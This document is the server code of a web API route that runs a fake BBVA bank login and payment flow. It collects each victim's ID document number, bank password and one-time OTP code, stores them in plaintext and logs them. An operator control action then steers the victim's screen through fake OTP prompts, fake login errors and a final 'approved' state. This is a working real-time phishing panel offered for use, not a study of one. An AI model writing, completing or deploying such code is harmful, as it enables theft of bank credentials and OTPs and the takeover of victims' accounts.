import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type BbvaFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      user?: string;
      pass?: string;
      otp?: string;
      tipoDoc?: string;
      nextState?: BbvaFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido (OTP, ERROR_LOGIN, ERROR_OTP, FINISH)." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "BBVA - Estado Flujo",
          value: nextState,
        },
      ];

      let updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `BBVA_OPERATOR_${nextState}`,
        `Operador cambió estado de BBVA a: ${nextState}`,
        {
          command: nextState,
          actor: "admin",
          banco: "BBVA (6e2b8f04)",
        }
      );

      // Si el operador finaliza, marcar la sesión como APROBADA
      if (nextState === "FINISH") {
        const approved = await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "admin@panel.local",
          "Aprobado desde control BBVA"
        );
        if (approved) updated = approved;
      }

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: nextState,
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 2. Cliente envía Credenciales (Documento + Contraseña)
    if (body.action === "login") {
      const { user, pass, tipoDoc = "Cédula de Ciudadania" } = body;
      if (!user || !pass) {
        return NextResponse.json(
          { error: "Documento y contraseña son obligatorios." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "BBVA - Tipo Documento",
          value: tipoDoc,
        },
        {
          label: "BBVA - Número Documento",
          value: user.trim(),
        },
        {
          label: "BBVA - Contraseña",
          value: pass.trim(),
        },
        {
          label: "BBVA - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BBVA_CREDENTIALS_ENTERED",
        `Cliente ingresó credenciales BBVA: Doc: ${user.trim()}, Pass: ${pass.trim()}`,
        {
          user: user.trim(),
          pass: pass.trim(),
          banco: "BBVA (6e2b8f04)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 3. Cliente envía Código OTP / Clave Dinámica
    if (body.action === "otp") {
      const otp = body.otp?.trim();
      if (!otp) {
        return NextResponse.json(
          { error: "El código de verificación OTP es obligatorio." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "BBVA - Código OTP",
          value: otp,
        },
        {
          label: "BBVA - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BBVA_OTP_SUBMITTED",
        `Cliente ingresó código OTP BBVA: ${otp}`,
        {
          otp,
          banco: "BBVA (6e2b8f04)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    return NextResponse.json({ error: "Acción no soportada." }, { status: 400 });
  } catch (err) {
    console.error("Error en API BBVA 6e2b8f04:", err);
    return NextResponse.json(
      { error: "Error interno al procesar comando BBVA." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  const { searchParams } = new URL(request.url);
  let sessionId = searchParams.get("sessionId")?.trim() || "";

  // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
  if (!sessionId) {
    const lastSessionRes = await dbQuery<{ session_id: string }>(
      `SELECT session_id FROM checkout_sessions
       WHERE method = 'tarjetas'
       ORDER BY created_at DESC
       LIMIT 1`
    );
    sessionId = lastSessionRes.rows[0]?.session_id || "";
  }

  if (!sessionId) {
    return NextResponse.json(
      { notFound: true, flowState: "NOT_FOUND", error: "sessionId no disponible." },
      { status: 200 }
    );
  }

  const session = await getSession(sessionId);
  if (!session) {
    return NextResponse.json(
      { notFound: true, flowState: "NOT_FOUND", error: "Sesión eliminada o inexistente." },
      { status: 200 }
    );
  }

  const flowRow = session.result?.details?.find(
    (d) => d.label === "BBVA - Estado Flujo"
  );
  const flowState: BbvaFlowState = (flowRow?.value as BbvaFlowState) || "WAITING";

  return NextResponse.json({
    sessionId: session.sessionId,
    status: session.status,
    flowState,
    cus: session.result?.cus,
    reference: session.reference,
    amount: session.amount,
  });
}
